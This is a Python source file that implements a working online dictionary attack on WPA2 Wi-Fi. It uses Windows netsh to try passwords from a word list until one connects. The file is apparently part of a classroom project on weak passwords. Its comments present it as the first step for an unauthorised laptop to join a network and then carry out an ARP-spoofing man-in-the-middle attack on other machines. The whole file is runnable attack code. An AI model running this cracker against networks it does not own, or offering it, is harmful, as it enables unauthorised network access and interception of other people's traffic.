# wifi_crack.py
# STEP 0 (optional): how Laptop C gets ONTO the Wi-Fi in the first place.
#
# The rest of the project assumes C is already on the same Wi-Fi as A and B.
# This file shows the step BEFORE that: guessing the Wi-Fi password so C can join
# a network it was never given the key to.
#
# THE HONEST TRUTH ABOUT WHAT IS POSSIBLE HERE
#   A "real hacker" cracks Wi-Fi OFFLINE: capture the WPA2 4-way handshake with a
#   special monitor-mode adapter, then try billions of passwords per second with
#   hashcat on a GPU. Normal Windows laptops CANNOT do that - the built-in Wi-Fi
#   driver has no monitor mode or packet injection. So we use the only method that
#   really works on this hardware:
#
#   ONLINE DICTIONARY ATTACK
#     For each password in a word list, actually ask Windows to connect to the
#     network with that password. If Windows reaches the "connected" state, that
#     password was right. If not, try the next one.
#
#   This is slow (a few seconds per guess) and NOISY (the router sees every failed
#   attempt, and many routers temporarily lock you out after a burst). It ONLY
#   finds the password if it is in your list. That is the whole security lesson:
#     - a weak password ("12345678", "password", the family name) IS in every list
#       -> found in seconds.
#     - a long random password is in NO list -> never found. Encryption of the
#       Wi-Fi link holds, exactly like the AES voice does.
#
# USE ON YOUR OWN NETWORK ONLY. This is a classroom demo of why weak Wi-Fi
# passwords are dangerous - run it against the network you own and were told to
# test, nothing else.
#
# Windows only (uses netsh wlan). C must run as Administrator to add profiles.

import subprocess
import tempfile
import os
import time
from xml.sax.saxutils import escape


# ---- netsh helper -----------------------------------------------------------
# Same style as arp_mitm.py: run netsh quietly and hand back the result.
def _netsh(args):
    return subprocess.run(
        ["netsh"] + args,
        capture_output=True, text=True, check=False,
        creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0))


# A WPA2-PSK (AES) Wi-Fi profile. Windows needs this little XML file to describe
# the network and the password before it will try to connect. {ssid} and {key}
# are filled in (and XML-escaped) for each guess.
_PROFILE_XML = """<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
  <name>{ssid}</name>
  <SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig>
  <connectionType>ESS</connectionType>
  <connectionMode>manual</connectionMode>
  <MSM><security>
    <authEncryption>
      <authentication>WPA2PSK</authentication>
      <encryption>AES</encryption>
      <useOneX>false</useOneX>
    </authEncryption>
    <sharedKey>
      <keyType>passPhrase</keyType>
      <protected>false</protected>
      <keyMaterial>{key}</keyMaterial>
    </sharedKey>
  </security></MSM>
</WLANProfile>
"""


def build_profile_xml(ssid, password):
    """Return the WLAN profile XML for this SSID + password (both XML-escaped)."""
    return _PROFILE_XML.format(ssid=escape(ssid), key=escape(password))


def list_networks():
    """Names (SSIDs) of the Wi-Fi networks in range, so the user can pick a target."""
    result = _netsh(["wlan", "show", "networks"])
    names = []
    for line in result.stdout.splitlines():
        # Lines look like:  "SSID 1 : MyNetwork"
        if ":" in line and line.strip().upper().startswith("SSID"):
            name = line.split(":", 1)[1].strip()
            if name and name not in names:
                names.append(name)
    return names


def connected_ssid():
    """The SSID Windows is currently joined to, or '' if not connected.

    We match on the SSID *value* (the network's name), which is the same in every
    Windows language - unlike the word "connected", which is translated. We skip
    the BSSID line (that is the access point's MAC, not the network name).
    """
    result = _netsh(["wlan", "show", "interfaces"])
    for line in result.stdout.splitlines():
        if ":" not in line:
            continue
        key, value = line.split(":", 1)
        key, value = key.strip().upper(), value.strip()
        if key == "SSID":            # exactly "SSID", not "BSSID", not "AP BSSID"
            return value
    return ""


def _parse_passwords(text):
    """Turn a block of text (one password per line) into a clean, de-duplicated list.

    Blank lines and leading/trailing spaces are dropped; order is kept. WPA2
    passwords must be 8..63 characters, so anything outside that cannot be a valid
    key and is skipped (saves pointless connection attempts).
    """
    seen = set()
    passwords = []
    for line in text.splitlines():
        pw = line.strip()
        if not pw or len(pw) < 8 or len(pw) > 63:
            continue
        if pw in seen:
            continue
        seen.add(pw)
        passwords.append(pw)
    return passwords


def load_wordlist(path):
    """Read a word-list file into a clean password list. UTF-8, ignores bad bytes."""
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        return _parse_passwords(f.read())


def _try_password(ssid, password, settle_seconds=7.0):
    """Make ONE real connection attempt. True if Windows actually connects.

    Steps: write the profile, add it, ask to connect, then watch the interface for
    up to settle_seconds. A wrong password never reaches "connected", so we just
    see the SSID never appear and give up.
    """
    xml = build_profile_xml(ssid, password)
    # Write the profile to a temp file for "netsh wlan add profile".
    handle, xml_path = tempfile.mkstemp(suffix=".xml")
    try:
        with os.fdopen(handle, "w", encoding="utf-8") as f:
            f.write(xml)
        _netsh(["wlan", "add", "profile", "filename=" + xml_path, "user=current"])
        _netsh(["wlan", "connect", "name=" + ssid, "ssid=" + ssid])

        # Poll: association + DHCP take a moment, so keep checking until it either
        # connects or the time runs out.
        deadline = time.time() + settle_seconds
        while time.time() < deadline:
            if connected_ssid() == ssid:
                return True
            time.sleep(0.6)
        return False
    finally:
        try:
            os.remove(xml_path)
        except OSError:
            pass


def crack(ssid, passwords, on_log=print, should_stop=lambda: False):
    """Try every password in order. Returns the one that works, or None.

    on_log(text)        - progress, one line per guess (for the GUI feed)
    should_stop()       - return True to abort early (the GUI's Stop button)

    On success we LEAVE C connected to the network (that is the point - C is now
    on the Wi-Fi and can go on to the ARP-spoof attack).
    """
    if not passwords:
        on_log("No usable passwords in the list (WPA2 keys must be 8-63 characters).")
        return None

    # Start from a clean slate: drop any connection and any SAVED profile for this
    # SSID, otherwise a password Windows already remembers would look like a
    # "crack" that our guessing did not actually achieve.
    _netsh(["wlan", "disconnect"])
    _netsh(["wlan", "delete", "profile", "name=" + ssid])

    on_log("Starting online dictionary attack on Wi-Fi \"" + ssid + "\"  ("
           + str(len(passwords)) + " passwords to try).")
    on_log("This is slow - a few seconds each - and the router sees every attempt.")

    for index, password in enumerate(passwords, start=1):
        if should_stop():
            on_log("Stopped by user after " + str(index - 1) + " attempts.")
            return None
        on_log("  [" + str(index) + "/" + str(len(passwords)) + "] trying: " + password)
        if _try_password(ssid, password):
            on_log("PASSWORD FOUND: \"" + ssid + "\" = " + password)
            on_log("C is now connected to the network - ready for the real attack.")
            return password

    on_log("Word list exhausted - password not found. (A strong password is in no "
           "list; that is exactly why it is safe.)")
    return None


# ---- tiny self-check (no Wi-Fi hardware needed) ----------------------------
# Runs the pure logic - XML building and word-list cleaning - so a typo here is
# caught without having to stand next to a router.  Run:  python wifi_crack.py
if __name__ == "__main__":
    # XML escaping: a password with an ampersand must not break the XML.
    xml = build_profile_xml("My&Net", "pa<ss>&word")
    assert "<name>My&amp;Net</name>" in xml, "SSID not escaped"
    assert "pa&lt;ss&gt;&amp;word" in xml, "password not escaped"

    # Word-list cleaning: trims spaces, drops blanks, de-duplicates, and enforces
    # the WPA2 8..63 length rule.
    cleaned = _parse_passwords(
        "  12345678 \n\nshort\n12345678\nthisisalongenoughpassword\n" + ("x" * 64) + "\n")
    assert cleaned == ["12345678", "thisisalongenoughpassword"], cleaned

    print("wifi_crack self-check passed.")
